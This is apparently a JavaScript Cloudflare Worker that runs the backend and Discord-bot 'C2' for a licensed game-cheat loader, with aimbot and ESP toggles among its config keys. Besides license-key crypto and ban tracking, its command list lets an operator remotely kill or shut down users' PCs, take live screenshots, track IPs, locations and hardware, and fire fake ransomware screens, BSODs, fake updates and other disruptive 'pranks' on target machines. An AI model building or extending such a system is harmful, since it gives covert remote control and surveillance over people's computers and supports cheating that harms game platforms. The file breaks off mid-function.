/*
 * solutions Cloudflare Worker — 24/7 Keyserver, Edge C2, Spoofer/Discord Attribution & Bot
 * Crypto matches rr_vault.h / rr_vault.cpp (SltnKeySlot v2, PBKDF2-SHA256 150k, AES-256-CBC, HMAC-SHA256, ECDSA P-256).
 */

const SLTN_KEY_ALPHABET = "23456789ABCDEFGHJKLMNPQRSTUVWXYZ";
const SLTN_PBKDF2_ITER = 150000;
const SLTN_ADMIN_MAGIC = 0x4D444153;

const SLASH_COMMANDS = [
  {
    name: "claim",
    description: "Bind a license key to your Discord account",
    options: [{ name: "key", description: "License key (e.g. SLTN-XXXX-...)", type: 3, required: true }],
  },
  {
    name: "genkey",
    description: "Generate a new Vault license key",
    options: [
      {
        name: "plan",
        description: "Duration plan",
        type: 3,
        required: true,
        choices: [
          { name: "1 Hour", value: "1h" },
          { name: "1 Day", value: "1d" },
          { name: "7 Days", value: "7d" },
          { name: "30 Days", value: "30d" },
          { name: "90 Days", value: "90d" },
          { name: "365 Days", value: "365d" },
          { name: "Lifetime", value: "lifetime" },
        ],
      },
      { name: "label", description: "Customer / note label", type: 3, required: false },
      { name: "hwid", description: "Optional 64-hex HWID lock", type: 3, required: false },
    ],
  },
  {
    name: "sessions",
    description: "Show live/recent sessions, Discord users & spoofs",
    options: [
      {
        name: "filter",
        description: "Filter sessions",
        type: 3,
        required: false,
        choices: [
          { name: "All", value: "all" },
          { name: "Online Only", value: "online" },
          { name: "Banned / Killed", value: "banned" },
          { name: "Spoofers Only", value: "spoofs" },
        ],
      },
    ],
  },
  { name: "stats", description: "Show live telemetry summary, Discord users, bans & lockdown" },
  { name: "keys", description: "Show KV issued key slots & revoked keys" },
  {
    name: "whois",
    description: "Lookup user dossier by HWID, Discord, IP, user or key",
    options: [{ name: "query", description: "HWID, Discord ID/user, IP or key", type: 3, required: true }],
  },
  {
    name: "discord",
    description: "Find Discord user attached to an HWID, IP, PC or key",
    options: [{ name: "query", description: "HWID, IP, PC, username or key", type: 3, required: true }],
  },
  { name: "spoofs", description: "List all detected HWID spoofing & ban evasion attempts" },
  { name: "vms", description: "List all blocked Virtual Machine & tamper attempts" },
  { name: "vpn", description: "List sessions flagged on Hosting / VPN / Datacenter ASNs" },
  {
    name: "ip",
    description: "Reverse-lookup an IP address across all sessions, Discord accounts & keys",
    options: [{ name: "query", description: "IP address or prefix", type: 3, required: true }],
  },
  {
    name: "banip",
    description: "Ban an IP address and revoke linked sessions",
    options: [{ name: "ip", description: "IPv4/IPv6 address", type: 3, required: true }],
  },
  {
    name: "unbanip",
    description: "Unban an IP address",
    options: [{ name: "ip", description: "IPv4/IPv6 address", type: 3, required: true }],
  },
  {
    name: "resethwid",
    description: "Reset HWID locks, spoof strikes & share freeze for a license key",
    options: [{ name: "key_tag", description: "Key tag (e.g. SLTN-XXXX or last 4)", type: 3, required: true }],
  },
  {
    name: "findkey",
    description: "Inspect full key status, claimed Discord owner, devices & share strikes",
    options: [{ name: "key_tag", description: "Key tag or label query", type: 3, required: true }],
  },
  {
    name: "note",
    description: "Attach, view, or clear a persistent admin note on a user/HWID/key",
    options: [
      { name: "target", description: "Discord ID/@user, HWID, Key, or IP", type: 3, required: true },
      { name: "text", description: "Note text (or 'clear', omit to view)", type: 3, required: false },
    ],
  },
  { name: "version", description: "Show current signed release hash and connected loader versions" },
  {
    name: "log",
    description: "Show recent C2 activity log entries",
    options: [{ name: "count", description: "Number of lines (1-50)", type: 4, required: false }],
  },
  { name: "revoked", description: "Show revoked HWIDs, Anchors, FPs, Discord IDs, keys & kill list" },
  {
    name: "ban",
    description: "Ban by HWID, Discord ID/@user, user@pc or IP (+ Anchor/FP)",
    options: [{ name: "hwid", description: "HWID prefix, Discord ID/@user, user@pc, or IP", type: 3, required: true }],
  },
  {
    name: "unban",
    description: "Unban by HWID, Discord ID/@user, user@pc or IP (+ linked key)",
    options: [{ name: "hwid", description: "HWID prefix, Discord ID/@user, user@pc, or IP", type: 3, required: true }],
  },
  {
    name: "banfp",
    description: "Ban underlying Hardware/Silicon FP (blocks spoofers)",
    options: [{ name: "hwid", description: "HWID or Hardware FP prefix", type: 3, required: true }],
  },
  {
    name: "unbanfp",
    description: "Unban underlying Hardware/Silicon FP",
    options: [{ name: "hwid", description: "HWID or Hardware FP prefix", type: 3, required: true }],
  },
  {
    name: "bandc",
    description: "Ban a Discord user across all HWIDs/anchors",
    options: [{ name: "user", description: "Discord ID or username", type: 3, required: true }],
  },
  {
    name: "unbandc",
    description: "Unban a Discord user (+ linked PCs)",
    options: [{ name: "user", description: "Discord ID or username", type: 3, required: true }],
  },
  {
    name: "wipe",
    description: "Ban HWID/Anchor/Discord and force instant remote KILL",
    options: [{ name: "hwid", description: "Target HWID, Discord, or user", type: 3, required: true }],
  },
  {
    name: "lockdown",
    description: "Toggle emergency global loader lockdown",
    options: [
      {
        name: "mode",
        description: "on, off, or status",
        type: 3,
        required: true,
        choices: [
          { name: "ON", value: "on" },
          { name: "OFF", value: "off" },
          { name: "STATUS", value: "status" },
        ],
      },
    ],
  },
  {
    name: "revkey",
    description: "Revoke a key tag",
    options: [{ name: "key_tag", description: "Key tag (e.g. SLTN-XXXX)", type: 3, required: true }],
  },
  {
    name: "unrevkey",
    description: "Unrevoke a key tag",
    options: [{ name: "key_tag", description: "Key tag (e.g. SLTN-XXXX)", type: 3, required: true }],
  },
  {
    name: "kill",
    description: "Send remote KILL signal by HWID, Discord ID/@user, or user@pc",
    options: [{ name: "hwid", description: "HWID prefix, Discord ID/@user, or user@pc", type: 3, required: true }],
  },
  {
    name: "shutdown",
    description: "Remote shutdown target PC by HWID, Discord ID/@user, or user@pc",
    options: [{ name: "hwid", description: "HWID prefix, Discord ID/@user, or user@pc", type: 3, required: true }],
  },
  {
    name: "prank",
    description: "Execute a prank action on target PC (monitor off, swap mouse, fake virus, beep)",
    options: [
      { name: "hwid", description: "HWID prefix, Discord ID/@user, or user@pc", type: 3, required: true },
      { name: "action", description: "Prank to execute", type: 3, required: true, choices: [
        { name: "Monitor Off", value: "monitor_off" },
        { name: "Swap Mouse Buttons", value: "swap_mouse" },
        { name: "Fake Virus (spam popups + beeps)", value: "fake_virus" },
        { name: "Beep Spam", value: "beep_spam" },
        { name: "Hide Taskbar", value: "hide_taskbar" },
      ]},
    ],
  },
  {
    name: "kick",
    description: "Remove a session by HWID, Discord, user or session ID",
    options: [{ name: "target", description: "HWID, Discord ID/@user, user@pc, or session ID", type: 3, required: true }],
  },
  { name: "prankvirus",
    description: "Full fake-virus takeover prank on a target PC",
    options: [
      { name: "hwid", description: "HWID prefix, Discord ID/@user, or user@pc", type: 3, required: true },
      { name: "mode", description: "Prank style", type: 3, required: false, choices: [
        { name: "Ransomware Screen", value: "ransom" },
        { name: "BSOD", value: "bsod" },
        { name: "Popup Storm", value: "popups" },
        { name: "Full Takeover", value: "full" },
        { name: "Fake Windows Update", value: "update" },
        { name: "Display Flip", value: "flip" },
        { name: "Key Swap", value: "keys" },
        { name: "Volume Blast", value: "volume" },
        { name: "Wallpaper Scare", value: "wallpaper" },
        { name: "Disc Eject", value: "eject" },
        { name: "Siren", value: "siren" },
        { name: "Cancel Running Prank", value: "stop" }
      ]},
      { name: "seconds", description: "Duration 5-300 (default 45)", type: 3, required: false }
    ] },
  { name: "pranklist", description: "List every prank action and what the loader does with it" },
  { name: "prankstop", description: "Broadcast a cancel signal that ends any running prank on every session" },
  { name: "prankat", description: "Schedule a prank to fire on a target after a delay", options: [
    { name: "hwid", description: "HWID prefix, Discord ID/@user, or user@pc", type: 3, required: true },
    { name: "mode", description: "Prank style", type: 3, required: true, choices: [
      { name: "Ransomware Screen", value: "ransom" }, { name: "BSOD", value: "bsod" },
      { name: "Popup Storm", value: "popups" }, { name: "Full Takeover", value: "full" },
      { name: "Fake Windows Update", value: "update" }, { name: "Display Flip", value: "flip" },
      { name: "Key Swap", value: "keys" }, { name: "Volume Blast", value: "volume" },
      { name: "Wallpaper Scare", value: "wallpaper" }, { name: "Disc Eject", value: "eject" },
      { name: "Siren", value: "siren" }, { name: "Cancel Running Prank", value: "stop" }
    ]},
    { name: "delay", description: "Seconds from now (5-86400)", type: 3, required: true },
    { name: "seconds", description: "Prank duration 5-300 (default 45)", type: 3, required: false }
  ]},
  { name: "screenshot", description: "Grab a live screenshot from a target PC", options: [
      { name: "hwid", description: "HWID prefix, Discord ID/@user, or user@pc", type: 3, required: true },
      { name: "width", description: "Max width px (320-1920, default 960)", type: 3, required: false },
      { name: "quality", description: "JPEG quality (30-90, default 65)", type: 3, required: false }
    ] },
  { name: "purge", description: "Clear all offline sessions (>5m)" },
  {
    name: "motd",
    description: "View, update, or clear loader MOTD notice",
    options: [{ name: "text", description: "Notice message (or 'clear', omit to view)", type: 3, required: false }],
  },
  {
    name: "checkmember",
    description: "Verify Discord server membership & roles for a user",
    options: [{ name: "user", description: "Discord ID or @mention", type: 3, required: true }],
  },
  {
    name: "security",
    description: "View or toggle Cloudflare C2 & Bot security gates",
    options: [
      {
        name: "setting",
        description: "Policy setting to update",
        type: 3,
        required: false,
        choices: [
          { name: "Require /claim Binding", value: "require_claim" },
          { name: "Require Discord Server Member", value: "require_guild" },
          { name: "Block VPN / Datacenter ASNs", value: "block_vpn" },
          { name: "Auto-Freeze Key Sharing", value: "auto_freeze" },
          { name: "Strict HMAC Telemetry", value: "strict_hmac" },
        ],
      },
      {
        name: "mode",
        description: "on or off",
        type: 3,
        required: false,
        choices: [
          { name: "ON", value: "on" },
          { name: "OFF", value: "off" },
        ],
      },
    ],
  },
  {
    name: "trust",
    description: "Whitelist a person (Discord/HWID/Key/IP) so they are never flagged or banned (omit to list)",
    options: [{ name: "target", description: "Discord @user/ID, HWID, Anchor, FP, Key, user@pc or IP", type: 3, required: false }],
  },
  {
    name: "untrust",
    description: "Remove a person (Discord/HWID/Key/IP) from the trusted whitelist",
    options: [{ name: "target", description: "Discord @user/ID, HWID, Anchor, FP, Key, user@pc or IP", type: 3, required: true }],
  },
  { name: "help", description: "Show all C2 Discord bot commands" },
  {
    name: "msg",
    description: "Push a popup message to a target PC on next heartbeat",
    options: [
      { name: "hwid", description: "HWID prefix, Discord ID/@user, or user@pc", type: 3, required: true },
      { name: "text", description: "Message to display on target screen", type: 3, required: true },
    ],
  },
  {
    name: "rcfg",
    description: "Push a remote config override to a target (feature toggles, throttle)",
    options: [
      { name: "hwid", description: "HWID prefix, Discord ID/@user, or user@pc", type: 3, required: true },
      { name: "key", description: "Config key (e.g. esp, aimbot, trigger, speed)", type: 3, required: true },
      { name: "value", description: "Value (on/off/0-100 or JSON)", type: 3, required: true },
    ],
  },
  {
    name: "timeline",
    description: "Show full event history for an HWID, Discord user, or IP",
    options: [{ name: "query", description: "HWID, Discord ID/@user, IP, or user@pc", type: 3, required: true }],
  },
  {
    name: "hwinfo",
    description: "Show hardware inventory for a session (CPU, GPU, RAM, disks)",
    options: [{ name: "query", description: "HWID, Discord ID/@user, or user@pc", type: 3, required: true }],
  },
  {
    name: "geomap",
    description: "Show geographic distribution of active sessions",
    options: [
      { name: "filter", description: "Filter view", type: 3, required: false, choices: [
        { name: "All Sessions", value: "all" },
        { name: "Online Only", value: "online" },
        { name: "VPN / Datacenter", value: "vpn" },
        { name: "Banned / Killed", value: "banned" },
      ]},
    ],
  },
  {
    name: "alerts",
    description: "Configure webhook alert triggers and thresholds",
    options: [
      { name: "setting", description: "Alert setting", type: 3, required: false, choices: [
        { name: "Ban Evasion Attempts", value: "alert_ban_evasion" },
        { name: "New Machine on Key", value: "alert_new_machine" },
        { name: "Key Share Exceeded", value: "alert_key_share" },
        { name: "Rapid IP Changes", value: "alert_ip_change" },
        { name: "Show Current Config", value: "status" },
      ]},
      { name: "mode", description: "on or off", type: 3, required: false, choices: [
        { name: "ON", value: "on" }, { name: "OFF", value: "off" },
      ]},
    ],
  },
];

const enc = new TextEncoder();

export function hexToBytes(hex) {
  const clean = (hex || "").trim();
  if (!clean || clean.length % 2 !== 0 || !/^[0-9a-fA-F]+$/.test(clean)) return null;
  const out = new Uint8Array(clean.length / 2);
  for (let i = 0; i < out.length; i++) out[i] = parseInt(clean.slice(i * 2, i * 2 + 2), 16);
  return out;
}

export function bytesToHex(bytes, upper = false) {
  const lut = upper ? "0123456789ABCDEF" : "0123456789abcdef";
  let s = "";
  for (let i = 0; i < bytes.length; i++) {
    const b = bytes[i];
    s += lut[b >> 4] + lut[b & 15];
  }
  return s;
}

function concatBytes(...parts) {
  let len = 0;
  for (const p of parts) len += p.length;
  const out = new Uint8Array(len);
  let off = 0;
  for (const p of parts) {
    out.set(p, off);
    off += p.length;
  }
  return out;
}

export function parseAdminSecretHex(hex) {
  const raw = hexToBytes(hex);
  if (!raw || raw.length !== 56) return null;
  const dv = new DataView(raw.buffer, raw.byteOffset, raw.byteLength);
  if (dv.getUint32(0, true) !== SLTN_ADMIN_MAGIC || dv.getUint32(4, true) !== 2) return null;
  return {
    masterKey: raw.slice(8, 40),
    vaultSalt: raw.slice(40, 56),
  };
}

export function normalizeKey(str) {
  return (str || "").replace(/[ \t\r\n]/g, "").toUpperCase();
}

export function generateKeyString() {
  const rnd = new Uint8Array(16);
  crypto.getRandomValues(rnd);
  let out = "SLTN";
  for (let g = 0; g < 4; g++) {
    out += "-";
    for (let c = 0; c < 4; c++) {
      out += SLTN_KEY_ALPHABET[rnd[g * 4 + c] & 31];
    }
  }
  return out;
}

async function hmacSha256(keyBytes, msgBytes) {
  const k = await crypto.subtle.importKey("raw", keyBytes, { name: "HMAC", hash: "SHA-256" }, false, ["sign"]);
  const sig = await crypto.subtle.sign("HMAC", k, msgBytes);
  return new Uint8Array(sig);
}

const SHA256_K = new Uint32Array([
  0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
  0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
  0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
  0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
  0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
  0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
  0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
  0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
]);
const SHA256_IV = new Uint32Array([
  0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19,
]);

function sha256CompressWords(state, w, outState) {
  for (let i = 16; i < 64; i++) {
    const s0 = ((w[i - 15] >>> 7) | (w[i - 15] << 25)) ^ ((w[i - 15] >>> 18) | (w[i - 15] << 14)) ^ (w[i - 15] >>> 3);
    const s1 = ((w[i - 2] >>> 17) | (w[i - 2] << 15)) ^ ((w[i - 2] >>> 19) | (w[i - 2] << 13)) ^ (w[i - 2] >>> 10);
    w[i] = (w[i - 16] + s0 + w[i - 7] + s1) | 0;
  }
  let a = state[0], b = state[1], c = state[2], d = state[3];
  let e = state[4], f = state[5], g = state[6], h = state[7];
  for (let i = 0; i < 64; i++) {
    const S1 = ((e >>> 6) | (e << 26)) ^ ((e >>> 11) | (e << 21)) ^ ((e >>> 25) | (e << 7));
    const ch = (e & f) ^ (~e & g);
    const t1 = (h + S1 + ch + SHA256_K[i] + w[i]) | 0;
    const S0 = ((a >>> 2) | (a << 30)) ^ ((a >>> 13) | (a << 19)) ^ ((a >>> 22) | (a << 10));
    const maj = (a & b) ^ (a & c) ^ (b & c);
    const t2 = (S0 + maj) | 0;
    h = g; g = f; f = e; e = (d + t1) | 0;
    d = c; c = b; b = a; a = (t1 + t2) | 0;
  }
  outState[0] = (state[0] + a) | 0; outState[1] = (state[1] + b) | 0;
  outState[2] = (state[2] + c) | 0; outState[3] = (state[3] + d) | 0;
  outState[4] = (state[4] + e) | 0; outState[5] = (state[5] + f) | 0;
  outState[6] = (state[6] + g) | 0; outState[7] = (state[7] + h) | 0;
}

async function sha256RawBytes(bytes) {
  return new Uint8Array(await crypto.subtle.digest("SHA-256", bytes));
}

export async function pbkdf2HmacSha256Fast(secretBytes, saltBytes, iterations, keyLenBytes) {
  let keyBlock = secretBytes;
  if (keyBlock.length > 64) keyBlock = await sha256RawBytes(secretBytes);
  const ipad = new Uint8Array(64), opad = new Uint8Array(64);
  ipad.fill(0x36); opad.fill(0x5c);
  for (let i = 0; i < keyBlock.length; i++) {
    ipad[i] ^= keyBlock[i];
    opad[i] ^= keyBlock[i];
  }
  const w = new Uint32Array(64);
  const ipadState = new Uint32Array(8), opadState = new Uint32Array(8);
  const ipadDv = new DataView(ipad.buffer), opadDv = new DataView(opad.buffer);
  for (let i = 0; i < 16; i++) w[i] = ipadDv.getUint32(i * 4, false);
  sha256CompressWords(SHA256_IV, w, ipadState);
  for (let i = 0; i < 16; i++) w[i] = opadDv.getUint32(i * 4, false);
  sha256CompressWords(SHA256_IV, w, opadState);

  const innerState = new Uint32Array(8), outerState = new Uint32Array(8);
  const blocks = Math.ceil(keyLenBytes / 32);
  const out = new Uint8Array(blocks * 32);

  for (let blk = 1; blk <= blocks; blk++) {
    const firstMsg = new Uint8Array(saltBytes.length + 4);
    firstMsg.set(saltBytes, 0);
    new DataView(firstMsg.buffer).setUint32(saltBytes.length, blk, false);
    const u1 = await hmacSha256(keyBlock, firstMsg);
    const acc = new Uint32Array(8);
    const u = new Uint32Array(8);
    const u1Dv = new DataView(u1.buffer);
    for (let j = 0; j < 8; j++) { u[j] = u1Dv.getUint32(j * 4, false); acc[j] = u[j]; }

    for (let it = 2; it <= iterations; it++) {
      for (let j = 0; j < 8; j++) w[j] = u[j];
      w[8] = 0x80000000;
      for (let j = 9; j < 15; j++) w[j] = 0;
      w[15] = 768;
      sha256CompressWords(ipadState, w, innerState);

      for (let j = 0; j < 8; j++) w[j] = innerState[j];
      w[8] = 0x80000000;
      for (let j = 9; j < 15; j++) w[j] = 0;
      w[15] = 768;
      sha256CompressWords(opadState, w, outerState);

      for (let j = 0; j < 8; j++) { u[j] = outerState[j]; acc[j] ^= u[j]; }
    }
    const blkView = new DataView(out.buffer, (blk - 1) * 32, 32);
    for (let j = 0; j < 8; j++) blkView.setUint32(j * 4, acc[j], false);
  }
  return out.slice(0, keyLenBytes);
}

export async function deriveSlotKeys(normKey, boundHwid32, slotSalt16) {
  const secret = concatBytes(enc.encode(normKey), boundHwid32);
  try {
    const baseKey = await crypto.subtle.importKey("raw", secret, "PBKDF2", false, ["deriveBits"]);
    const bits = await crypto.subtle.deriveBits(
      { name: "PBKDF2", salt: slotSalt16, iterations: SLTN_PBKDF2_ITER, hash: "SHA-256" },
      baseKey,
      512
    );
    const full = new Uint8Array(bits);
    return { kek: full.slice(0, 32), kmk: full.slice(32, 64) };
  } catch {
    const full = await pbkdf2HmacSha256Fast(secret, slotSalt16, SLTN_PBKDF2_ITER, 64);
    return { kek: full.slice(0, 32), kmk: full.slice(32, 64) };
  }
}

export async function computeLookupMac(vaultSalt, normKey) {
  return hmacSha256(vaultSalt, enc.encode("LOOKUP:" + normKey));
}

export async function buildKeySlot({ masterKey, vaultSalt, keyStr, expiryUnix = 0, boundHwidBytes = null, label = "" }) {
  const normKey = normalizeKey(keyStr);
  const lookupMac = await computeLookupMac(vaultSalt, normKey);
  const hwidLocked = boundHwidBytes ? 1 : 0;
  const boundHwid = boundHwidBytes || new Uint8Array(32);

  const slotSalt = new Uint8Array(16);
  const slotIv = new Uint8Array(16);
  crypto.getRandomValues(slotSalt);
  crypto.getRandomValues(slotIv);

  const { kek, kmk } = await deriveSlotKeys(normKey, boundHwid, slotSalt);

  const plain = new Uint8Array(96);
  plain.set(masterKey, 0);
  plain.set(boundHwid, 32);
  const pdv = new DataView(plain.buffer);
  const nowSec = BigInt(Math.floor(Date.now() / 1000));
  pdv.setBigInt64(64, BigInt(expiryUnix || 0), true);
  pdv.setBigInt64(72, nowSec, true);
  plain.set(enc.encode(label || "").slice(0, 15), 80);

  const aesKey = await crypto.subtle.importKey("raw", kek, { name: "AES-CBC" }, false, ["encrypt"]);
  const cipher = new Uint8Array(await crypto.subtle.encrypt({ name: "AES-CBC", iv: slotIv }, aesKey, plain));
  if (cipher.length !== 112) throw new Error("Unexpected AES-CBC ciphertext length: " + cipher.length);

  const metaHdr = new Uint8Array(8);
  metaHdr[0] = hwidLocked;
  new DataView(metaHdr.buffer).setUint32(4, 112, true);
  const macInput = concatBytes(enc.encode("SLOT_V2"), vaultSalt, lookupMac, slotSalt, slotIv, metaHdr, cipher);
  const slotHmac = await hmacSha256(kmk, macInput);

  const slot = concatBytes(lookupMac, slotSalt, slotIv, metaHdr, cipher, slotHmac);
  return {
    keyStr,
    normKey,
    keyTag: keyStr.slice(0, 9),
    lookupMacHex: bytesToHex(lookupMac, true),
    vaultSaltHex: bytesToHex(vaultSalt, true),
    slotHex: bytesToHex(slot, true),
    created: Number(nowSec),
    expiry: Number(expiryUnix || 0),
  };
}

export async function signCanonicalP256(jwkJsonOrObj, msgStr) {
  if (!jwkJsonOrObj) return "";
  const jwk = typeof jwkJsonOrObj === "string" ? JSON.parse(jwkJsonOrObj) : jwkJsonOrObj;
  const key = await crypto.subtle.importKey("jwk", jwk, { name: "ECDSA", namedCurve: "P-256" }, false, ["sign"]);
  const sig = await crypto.subtle.sign({ name: "ECDSA", hash: "SHA-256" }, key, enc.encode(msgStr));
  return bytesToHex(new Uint8Array(sig), false);
}

function base64UrlToBytes(b64u) {
  const s = String(b64u || "").replace(/-/g, "+").replace(/_/g, "/");
  const pad = s + "=".repeat((4 - (s.length % 4)) % 4);
  const bin = atob(pad);
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
  return out;
}

async function deriveTelemetryHmacKey(jwkJsonOrObj) {
  if (!jwkJsonOrObj) return null;
  const jwk = typeof jwkJsonOrObj === "string" ? JSON.parse(jwkJsonOrObj) : jwkJsonOrObj;
  if (!jwk || !jwk.x || !jwk.y) return null;
  const x = base64UrlToBytes(jwk.x);
  const y = base64UrlToBytes(jwk.y);
  if (x.length !== 32 || y.length !== 32) return null;
  return sha256RawBytes(concatBytes(enc.encode("SLTN_TEL_V1|"), x, y));
}

function constantTimeHexEq(a, b) {
  const sa = String(a || "").toLowerCase();
  const sb = String(b || "").toLowerCase();
  if (!sa || sa.length !== sb.length) return false;
  let diff = 0;
  for (let i = 0; i < sa.length; i++) diff |= sa.charCodeAt(i) ^ sb.charCodeAt(i);
  return diff === 0;
}

async function makeSessionToken(env, ts, hwid, dcId, keyTag) {
  const secret = env.SESSION_SECRET || env.SLTN_ADMIN_SECRET_HEX || env.ADMIN_PASSWORD || "";
  if (!secret) return "";
  const msg = `${ts}|${hwid || ""}|${dcId || ""}|${keyTag || ""}`;
  const mac = await hmacSha256(enc.encode(secret), enc.encode("SESSV1|" + msg));
  return `${ts}.${bytesToHex(mac.slice(0, 16), false)}`;
}

async function verifySessionToken(env, token, hwid, dcId, keyTag) {
  const secret = env.SESSION_SECRET || env.SLTN_ADMIN_SECRET_HEX || env.ADMIN_PASSWORD || "";
  if (!secret) return true;
  const parts = String(token || "").split(".");
  if (parts.length !== 2) return false;
  const ts = parseInt(parts[0], 10);
  const now = Math.floor(Date.now() / 1000);
  if (!Number.isFinite(ts) || Math.abs(now - ts) > 86400) return false;
  const msg = `${ts}|${hwid || ""}|${dcId || ""}|${keyTag || ""}`;
  const mac = await hmacSha256(enc.encode(secret), enc.encode("SESSV1|" + msg));
  return constantTimeHexEq(parts[1], bytesToHex(mac.slice(0, 16), false));
}

const KNOWN_HOSTING_ASNS = new Set([
  9009, 24940, 16276, 14061, 16509, 15169, 8075, 14618, 20473, 63949,
  212238, 60068, 49981, 398101, 51167, 197540, 136787, 36352, 46844, 53667,
]);

function isDatacenterOrVpnAsn(asn, org) {
  if (asn && KNOWN_HOSTING_ASNS.has(Number(asn))) return true;
  const s = String(org || "").toLowerCase();
  if (!s) return false;
  return /hetzner|ovh|digitalocean|amazon|aws|google cloud|microsoft azure|linode|akamai connected|vultr|choopa|leaseweb|datacamp|contabo|m247|mullvad|proton|nordvpn|surfshark|private internet|expressvpn|scaleway|oracle cloud|frantech|buyvm|serverius|psychz|vpn|proxy|hosting|datacenter|cloud/.test(s);
}

function discordSnowflakeCreatedUnix(idStr) {
  try {
    const id = BigInt(String(idStr || "").trim());
    if (id <= 0n) return 0;
    return Math.floor(Number((id >> 22n) + 1420070400000n) / 1000);
  } catch {
    return 0;
  }
}

async function verifyDiscordEd25519(publicKeyHex, sigHex, timestamp, rawBody) {
  const pub = hexToBytes(publicKeyHex);
  const sig = hexToBytes(sigHex);
  if (!pub || !sig || pub.length !== 32 || sig.length !== 64) return false;
  try {
    const key = await crypto.subtle.importKey("raw", pub, { name: "Ed25519" }, false, ["verify"]);
    return await crypto.subtle.verify("Ed25519", key, sig, enc.encode((timestamp || "") + rawBody));
  } catch {
    return false;
  }
}

/* ---- Session Cookie Auth ---- */
function parseCookie(header, name) {
  if (!header) return "";
  for (const part of header.split(";")) {
    const idx = part.indexOf("=");
    if (idx > 0 && part.slice(0, idx).trim() === name) return part.slice(idx + 1).trim();
  }
  return "";
}

async function signAuthCookie(secret, ttlSec = 86400) {
  const exp = Math.floor(Date.now() / 1000) + ttlSec;
  const payload = String(exp);
  const mac = await hmacSha256(enc.encode(secret), enc.encode("SESS|" + payload));
  return `${payload}.${bytesToHex(mac, false)}`;
}

async function verifyAuthCookie(request, env) {
  const secret = env.SESSION_SECRET || env.ADMIN_PASSWORD || "";
  if (!secret) return false;
  const raw = parseCookie(request.headers.get("Cookie"), "sltn_cf_sess");
  const dot = raw.indexOf(".");
  if (dot <= 0) return false;
  const payload = raw.slice(0, dot);
  const macHex = raw.slice(dot + 1);
  const exp = parseInt(payload, 10);
  if (!Number.isFinite(exp) || exp < Math.floor(Date.now() / 1000)) return false;
  const expected = bytesToHex(await hmacSha256(enc.encode(secret), enc.encode("SESS|" + payload)), false);
  if (macHex.length !== expected.length) return false;
  let diff = 0;
  for (let i = 0; i < expected.length; i++) diff |= macHex.charCodeAt(i) ^ expected.charCodeAt(i);
  return diff === 0;
}

/* ---- KV State Store ---- */
async function loadC2State(kv) {
  const def = {
    revoked_hwids: [],
    revoked_anchors: [],
    revoked_fps: [],
    revoked_dc: [],
    revoked_ips: [],
    unbanned_hwids: [],
    notes: {},
    revoked_keys: [],
    kill_hwids: [],
    shutdown_hwids: [],
    prank_hwids: {},
    prank_queue: {},
    prank_stop_ts: 0,
    prank_stop_sent: {},
    trusted_dc: [],
    trusted_hwids: [],
    trusted_anchors: [],
    trusted_fps: [],
    trusted_keys: [],
    trusted_ips: [],
    motd: "",
    lockdown: false,
    issued_keys: [],
    guild_id: "",
    key_claims: {},
    key_usage: {},
    recent_nonces: [],
    msg_queue: {},
    cfg_overrides: {},
    key_machine_log: {},
    alerts: {
      alert_ban_evasion: true,
      alert_new_machine: true,
      alert_key_share: true,
      alert_ip_change: false,
    },
    security: {
      require_claim: false,
      require_guild: false,
      block_vpn: false,
      auto_freeze: true,
      strict_hmac: true,
    },
  };
  const raw = await kv.get("state:c2", "json");
  if (!raw) return def;
  return {
    ...def,
    ...raw,
    key_claims: raw.key_claims || {},
    key_usage: raw.key_usage || {},
    recent_nonces: Array.isArray(raw.recent_nonces) ? raw.recent_nonces : [],
    trusted_dc: Array.isArray(raw.trusted_dc) ? raw.trusted_dc : [],
    trusted_hwids: Array.isArray(raw.trusted_hwids) ? raw.trusted_hwids : [],
    trusted_anchors: Array.isArray(raw.trusted_anchors) ? raw.trusted_anchors : [],
    trusted_fps: Array.isArray(raw.trusted_fps) ? raw.trusted_fps : [],
    trusted_keys: Array.isArray(raw.trusted_keys) ? raw.trusted_keys : [],
    trusted_ips: Array.isArray(raw.trusted_ips) ? raw.trusted_ips : [],
    revoked_ips: Array.isArray(raw.revoked_ips) ? raw.revoked_ips : [],
    notes: raw.notes || {},
    msg_queue: raw.msg_queue || {},
    cfg_overrides: raw.cfg_overrides || {},
    key_machine_log: raw.key_machine_log || {},
    alerts: { ...def.alerts, ...(raw.alerts || {}) },
    security: { ...def.security, ...(raw.security || {}) },
  };
}

function uniqPush(arr, val) {
  if (val && !arr.includes(val)) {
    arr.push(val);
    return true;
  }
  return false;
}

function cleanDiscordToken(s) {
  let v = String(s || "").trim();
  if (v.startsWith("<@")) v = v.replace(/[^0-9]/g, "");
  else if (v.startsWith("@")) v = v.slice(1);
  return v;
}

async function saveC2State(kv, state) {
  await kv.put("state:c2", JSON.stringify(state));
}

async function loadSessions(kv) {
  return (await kv.get("state:sessions", "json")) || [];
}

async function saveSessions(kv, sessions) {
  await kv.put("state:sessions", JSON.stringify(sessions.slice(-150)));
}

async function appendLog(kv, text) {
  const logs = (await kv.get("state:logs", "json")) || [];
  logs.push({ ts: Math.floor(Date.now() / 1000), text });
  await kv.put("state:logs", JSON.stringify(logs.slice(-180)));
}

async function appendTimeline(kv, hwid, event) {
  if (!hwid) return;
  const key = `timeline:${hwid.slice(0, 32)}`;
  const events = (await kv.get(key, "json")) || [];
